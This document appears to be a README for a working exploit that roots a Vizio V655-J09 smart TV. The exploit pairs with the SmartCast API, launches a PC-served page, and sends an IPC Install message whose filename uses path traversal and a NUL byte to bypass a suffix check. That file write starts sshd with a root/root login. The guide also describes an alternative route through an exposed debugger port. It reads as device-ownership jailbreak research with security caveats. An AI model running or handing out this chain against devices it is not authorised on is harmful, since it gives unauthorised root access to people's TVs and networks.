# Deploy from scratch (no existing app server)

This is the complete standalone walkthrough: **one PC + one HTML page**, no Kodi,
no media server, no pre-existing hosted page, no CDP.

## What you need

- A **Vizio V655-J09** on firmware `1.720.9.1-1` (tested; other firmware
  unverified).
- A **PC on the same LAN**, with **Python 3**.
- The TV **powered on** and showing its normal SmartCast UI.
- The TV's IP address (e.g. `192.168.1.17`) and the PC's LAN IP.
- Ability to allow one inbound TCP port from the TV to the PC (firewall).

## Step 1 — allow the TV to reach the PC (firewall)

Pick a port, e.g. **8099**, and allow inbound TCP to the PC only from the TV.

Windows (admin PowerShell):

```powershell
New-NetFirewallRule -DisplayName "Vizio root deploy (8099)" -Direction Inbound `
  -Protocol TCP -LocalPort 8099 -RemoteAddress <TV_IP> -Action Allow
```

Linux (ufw example):

```bash
sudo ufw allow from <TV_IP> to any port 8099 proto tcp
```

Make sure no other program is using that port on the PC.

## Step 2 — run the deployer

```powershell
cd deploy
python deploy.py --tv <TV_IP> --port 8099
```

or double-click `Deploy Root.cmd` (it asks for the TV IP and uses 8099).

Options: `--pc-ip <IP>` if auto-detection picks the wrong interface, `--no-pair`
to only use the saved token, `--port` to change the HTTP port.

What `deploy.py` does, in order:

1. Checks the TV's SmartCast API on `https://<TV_IP>:7345`.
2. Loads the saved token from `deploy/tv-session.json`; if none, pairs.
3. Serves `root-app.html` from this folder on `0.0.0.0:<port>`.
4. Calls `PUT /app/launch` with `NAME_SPACE 4`, `APP_ID 17`, `MESSAGE` = the page
   URL (`http://<PC_IP>:<port>/root-app.html`).
5. Waits up to 40 s for TCP 22, then prints the SSH command.

## Step 3 — pair (first run only)

`PUT /pairing/start` makes the TV show a **4-digit PIN**. Enter it at the
`PIN:` prompt. The script posts it to `/pairing/pair` with the challenge token
and saves the resulting `AUTH_TOKEN` to `deploy/tv-session.json`.

Later runs reuse the token. If the token is stale, the script pairs again
automatically.

## Step 4 — the TV runs the page

The TV switches to a page titled **“Vizio root trigger”**. Its JavaScript:

1. `GET http://127.0.0.1:7346/app/get_auth_token` → app token `A...`
2. `PUT http://127.0.0.1:7346/ipc/send` → `TOPIC: APIVersion` (sanity check)
3. `PUT http://127.0.0.1:7346/ipc/send` → `TOPIC: Install`, writes
   `/tmp/root-app-marker` (`root-app-ok`)
4. `PUT http://127.0.0.1:7346/ipc/send` → `TOPIC: Install`, writes
   `/tmp/sshd.up`

The `Install` message is:

```
LE32(fn_len) | filename | LE32(0) | LE32(data_len) | data
```

with `filename = "../" * 15 + "tmp/sshd.up\0.snap"` and empty data. The
traversal escapes the package directory; `.snap` satisfies the suffix check;
the NUL stops the open path at `/tmp/sshd.up`.

`sshd.service` (`/apps/sshd/app.sh`, already running and blocked in `inotifywait`
on `/tmp`) sees `/tmp/sshd.up` and starts
`/apps/sshd/app/usr/sbin/sshd -D -q -f /apps/sshd/app/etc/ssh/sshd_config`.
Port 22 normally opens within ~1 second.

## Step 5 — log in

```bash
ssh root@<TV_IP>
# password: root
```

Verify (don't just trust the prompt):

```bash
id
sed -n '/^Uid:/p;/^Gid:/p' /proc/self/status    # Uid: 0 0 0 0
```

## After a reboot

Root is **per-boot**: `/tmp` is tmpfs, so `/tmp/sshd.up` is gone and `sshd`
waits again. Run `deploy.py` again; with the cached token there is no PIN step.
If the pairing token is stale, the script will pair again.

To make sshd start automatically at boot, the file `/apps/sshd/devmode` would
have to exist (see `/apps/sshd/app.sh`). That is on the read-only rootfs and is
not done by this guide.

## Alternative launch path (optional)

If the TV is already showing a hosted web app (for example Kodi Cinema) and you
know its Conjure debugger port (dynamic high port; scan for `GET /json/version`
containing `Protocol-Version`), you can skip pairing: from that page's
JavaScript call `/app/get_auth_token` and then
`PUT http://127.0.0.1:7346/app/launch` with the app token and
`MESSAGE = http://<PC_IP>:8099/root-app.html`.

`tools/netcheck.py scan` finds the CDP port; `tools/tv_cdp.py` is a minimal CDP
client; `tools/trigger_sshd.py` does the IPC write through CDP instead of the
standalone page.

## Troubleshooting

| Symptom | Check |
| --- | --- |
| TV never loads the page | PC firewall rule (`8099`, remote `<TV_IP>`); port in use; `--pc-ip`; TV and PC on same subnet/VLAN |
| Page loads but says “Error: …” | the TV can't reach `127.0.0.1:7346` — page not running in the hosted web-app slot (app 17) |
| `/app/launch` says `NOT_AUTHORIZED` | stale token; let the script re-pair |
| Page runs but port 22 never opens | check via SSH? none; other firmware may not have the same handler; `/tmp/root-app-marker` shows whether the page's IPC write worked |
| Pairing PIN prompt gone | run again; pairing challenges are short-lived and can be cancelled with `/pairing/cancel` |

## Security notes

- Once sshd is running, TCP 22 accepts `root/root` from the LAN. Change the
  password and/or disable password auth when done
  (`/apps/sshd/app/etc/ssh/sshd_config`; authorized keys live at
  `/vendor/data/root/.ssh/authorized_keys`), or reboot to stop sshd.
- Nothing here changes firmware, rootfs or settings — it writes `/tmp/sshd.up`
  (and `/tmp/root-app-marker`) and starts sshd.
- Stop `deploy.py` (Ctrl+C) when finished so the page server is not left open.
- Use only on TVs you own; the vulnerable handler is firmware-specific.
